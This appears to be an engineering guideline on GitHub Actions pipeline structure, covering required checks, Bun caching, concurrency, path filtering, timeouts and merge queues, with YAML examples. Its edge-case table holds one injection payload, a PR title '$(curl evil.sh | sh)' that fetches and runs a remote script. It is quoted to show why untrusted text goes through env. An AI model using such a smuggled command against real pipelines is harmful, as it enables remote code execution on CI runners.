# GitHub Actions pipeline structure and speed

- **Situation:** "CI takes 15 minutes", cache `bun install`, a docs-only PR stuck on "Expected — Waiting for status to be reported", path filters, one setup repeated in every job, merge queue never merges, a scheduled workflow that stopped, flaky tests, the Actions minutes bill.
- **Skip when:** the deploy job, approvals and the release artifact: `devops/ci-cd.md`; secrets, tokens and fork safety: `devops/ci-secrets.md`. This file is the shape and speed of the check pipeline only.
- **Decision:** one `ci.yml` whose aggregate job `check` is the only required status and always reports; the work runs in parallel jobs (lint and types, tests, build) that share one local composite setup action with the Bun cache keyed on `bun.lock`; PR runs cancel superseded runs, `main` runs never do; path filtering happens inside the workflow (a `changes` job), never as workflow-level `paths:` on a required workflow. Job names and the 10-minute budget are defaults when the project has none.

## Levels

| Level | Pick when |
|---|---|
| Minimum | Any repo with CI: one required check that always reports, timeouts, frozen install, cancel superseded PR runs |
| Standard | Paying client: parallel jobs, composite setup, Bun cache, `changes` job, artifacts with short retention, Dependabot for actions |
| Advanced | Team or many repos: merge queue, reusable workflows shared across client repos, test split across a matrix |

## Rules

### Minimum — always, never cut

- Branch protection requires exactly one status, `check`, produced by a job with `if: always()` that fails when any job it needs failed or was cancelled. Never mark every job required: renaming or skipping one blocks every PR.
- Never put `paths:` or `paths-ignore:` on a workflow that produces a required status: a skipped workflow reports nothing, and the PR waits forever.
- Every job has `timeout-minutes` (the default is 360, so a hung test burns six hours of minutes).
- `concurrency` cancels in-progress runs for pull requests only: the group is the PR number on `pull_request` and the commit SHA otherwise, because a shared group on `main` cancels every pending run except the newest.
- `bun install --frozen-lockfile` everywhere; a lockfile out of date fails CI instead of installing something nobody reviewed.
- Untrusted text (`github.event.pull_request.title`, branch names, `github.head_ref`) reaches a `run:` only through `env:`, never as `${{ … }}` inside the script (`devops/ci-secrets.md`).

### Standard — adds

- Jobs run in parallel: `lint` (lint plus typecheck), `test` (Postgres service, migrations first), `build` (the release artifact of `devops/ci-cd.md`). The aggregate `check` needs all of them, so `deploy: needs: check` keeps working.
- Shared setup is one composite action in `.github/actions/setup/action.yml` (Bun version, cache, install); jobs call it after `actions/checkout`. One place to bump Bun.
- Cache `~/.bun/install/cache` (the global package cache), key `bun-<os>-<hash of bun.lock>`, `restore-keys` with the prefix. Never cache `node_modules` with a prefix fallback: it restores packages the lockfile no longer lists.
- A `changes` job compares the PR against its base and sets an output; heavy jobs skip on docs-only changes with `if:`, and `check` treats `skipped` as success. On `main` every job runs.
- Artifacts: `retention-days: 7`; names include the matrix key, because an artifact name can be uploaded once per run (`upload-artifact` v4).
- Dependabot updates the `github-actions` ecosystem weekly; actions are pinned to an exact version or a full SHA (`security/dependency-supply-chain.md`).
- A flaky test gets an issue and is fixed or quarantined within a week; never `continue-on-error` on the test job and never a blind job re-run as policy.

### Advanced — adds

- Merge queue on `main`: every required workflow also triggers on `merge_group`, or queued PRs never get their status.
- Shared pipelines across client repos as reusable workflows (`on: workflow_call`), called by full SHA, with inputs typed and secrets passed explicitly, never `secrets: inherit` into a third-party repo.
- Split slow test suites across a matrix by directory, each shard with its own Postgres service; total wall time is the budget, not the sum.

## Edge cases

| Case | Expected behaviour |
|---|---|
| Docs-only PR on a required workflow that has `paths-ignore: ['**.md']` | Status never reports, merge is blocked; the fix is the `changes` job plus an always-running `check` that passes when the work is skipped |
| `bun.lock` changed in the PR | Exact cache key misses, the prefix restores the older package cache, install fetches only new packages and a new cache is saved after the job |
| Data at 100×: 3,000 tests and a 20-minute run | Lint, tests and build in parallel; tests split into 3 matrix shards by directory with a database each; the cache hit keeps install under 30 s; wall time back under 10 minutes |
| Twice / parallel: five pushes to one PR in two minutes | The PR-number group with `cancel-in-progress` cancels the four older runs; five merges to `main` get five SHA groups, so every commit is checked and none is cancelled |
| A test hangs on an open handle | `timeout-minutes: 15` kills the job, `check` sees `cancelled` and fails; minutes spent are capped at 15 |
| Attacker opens a PR titled `$(curl evil.sh \| sh)` | The title is only ever read through `env:` as `"$Title"`, so it is printed, never executed |
| Merge queue enabled, workflow lacks `merge_group:` | PRs sit in the queue with "Expected" status; adding the trigger fixes it, not making the check optional |
| Matrix shards upload an artifact named `coverage` each | The second upload fails (v4 names are unique per run); name it `coverage-${{ matrix.shard }}` |
| Nightly `schedule:` workflow in a public repo with no commits for 60 days | GitHub disables it silently; server-side periodic work belongs to a systemd timer with a heartbeat (`devops/cron-systemd-timers.md`) |
| Required check renamed from `test` to `check` | Branch protection still waits for `test`; update the rule in the same PR, and only the aggregate name is ever required |

## Example — Standard, GitHub Actions

```yaml
name: setup
runs:
  using: composite
  steps:
    - uses: oven-sh/setup-bun@v2.0.2
      with:
        bun-version: 1.2.0
    - uses: actions/cache@v4.2.3
      with:
        path: ~/.bun/install/cache
        key: bun-${{ runner.os }}-${{ hashFiles('bun.lock') }}
        restore-keys: bun-${{ runner.os }}-
    - run: bun install --frozen-lockfile
      shell: bash
```

```yaml
on:
  pull_request:
  push:
    branches: [main]
  merge_group:

concurrency:
  group: ci-${{ github.event.pull_request.number || github.sha }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  changes:
    runs-on: ubuntu-24.04
    timeout-minutes: 3
    outputs:
      code: ${{ steps.diff.outputs.code }}
    steps:
      - uses: actions/checkout@v4.2.2
        with:
          fetch-depth: 0
      - id: diff
        env:
          Base: ${{ github.event.pull_request.base.sha }}
        run: |
          Files=$( [ -z "$Base" ] || git diff --name-only "$Base" HEAD ) || exit 1
          if [ -z "$Base" ] || printf '%s\n' "$Files" | grep -qvE '(\.md$|^docs/|^$)'; then
            echo "code=true" >> "$GITHUB_OUTPUT"
          else
            echo "code=false" >> "$GITHUB_OUTPUT"
          fi

  lint:
    needs: changes
    if: needs.changes.outputs.code == 'true'
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4.2.2
      - uses: ./.github/actions/setup
      - run: bun run typecheck
      - run: bun run lint

  check:
    if: always()
    needs: [changes, lint, test, build]
    runs-on: ubuntu-24.04
    timeout-minutes: 2
    steps:
      - if: contains(needs.*.result, 'failure') || contains(needs.*.result, 'cancelled')
        run: exit 1
```

`test` and `build` follow the `lint` shape with the Postgres service and the artifact steps of `devops/ci-cd.md`. On a push or `merge_group` event `Base` is empty, so every job runs; a failed `git diff` fails the job (and so `check`) instead of skipping the work. Other CI: GitLab uses `rules: changes:` per job and `needs:`; the "one aggregate required status" rule is the same.

## Verify

- [ ] `[M]` A PR that changes only `README.md` shows `check` green and is mergeable.
- [ ] `[M]` `grep -L "timeout-minutes" .github/workflows/*.yml` lists no file, and every job in each file has its own `timeout-minutes`.
- [ ] `[S]` Second run on the same lockfile logs a cache hit; install step under 30 s.
- [ ] `[S]` Breaking a lint rule turns `check` red even though `test` passed.
- [ ] `[A]` A PR enters the merge queue and merges without manual re-runs.

## Pitfalls

- **Every job marked required** → renaming or skipping one blocks all PRs → one aggregate `check`.
- **`if: success()` (the default) on the aggregate** → it is skipped when a dependency fails, and a skipped required check counts as passing → `if: always()` with the explicit result test.
- **Caching `node_modules` with `restore-keys`** → stale packages pass CI and fail in production → cache Bun's package cache, install frozen.

## Related

`devops/ci-cd.md` · `devops/ci-secrets.md` · `security/dependency-supply-chain.md` · `practices/git-workflow.md` · `devops/cron-systemd-timers.md`
